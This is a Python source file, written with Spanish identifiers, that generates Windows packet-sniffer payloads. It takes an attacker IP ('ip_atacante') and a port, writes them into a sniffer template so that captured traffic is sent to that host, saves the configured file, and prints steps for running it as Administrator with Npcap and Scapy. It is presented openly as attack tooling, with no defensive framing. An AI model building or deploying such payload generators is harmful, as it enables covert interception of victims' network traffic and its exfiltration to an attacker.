#!/usr/bin/env python3
# sniffer_generator.py

import os
import re

class SnifferGenerator:
    
    @staticmethod
    def generar_payload_py_windows(ip_atacante, puerto=5555):
        base_dir = os.path.dirname(os.path.abspath(__file__))
        payload_base = os.path.join(base_dir, "sniffer_payload_windows.py")
        
        if not os.path.exists(payload_base):
            return None
        
        with open(payload_base, "r", encoding='utf-8') as f:
            contenido = f.read()
        
        contenido = re.sub(r'SERVER_HOST = ".*"', f'SERVER_HOST = "{ip_atacante}"', contenido)
        contenido = re.sub(r'SERVER_PORT = \d+', f'SERVER_PORT = {puerto}', contenido)
        
        os.makedirs("payloads/sniffer", exist_ok=True)
        nombre_py = f"sniffer_windows_{ip_atacante.replace('.', '_')}.py"
        ruta_py = os.path.join("payloads/sniffer", nombre_py)
        
        with open(ruta_py, 'w', encoding='utf-8') as f:
            f.write(contenido)
        
        instrucciones = f"""
╔══════════════════════════════════════════════════════════════════╗
║  📋 INSTRUCCIONES PARA WINDOWS (SCAPY)                           ║
╠══════════════════════════════════════════════════════════════════╣
║                                                                   ║
║  1. INSTALAR Npcap: https://npcap.com                             ║
║     (marcar "WinPcap API-compatible mode")                        ║
║                                                                   ║
║  2. INSTALAR SCAPY:                                               ║
║     pip install scapy                                             ║
║                                                                   ║
║  3. EJECUTAR como Administrador:                                  ║
║     python {os.path.basename(ruta_py)}                            ║
║                                                                   ║
╚══════════════════════════════════════════════════════════════════╝
"""
        print(instrucciones)
        return ruta_py, instrucciones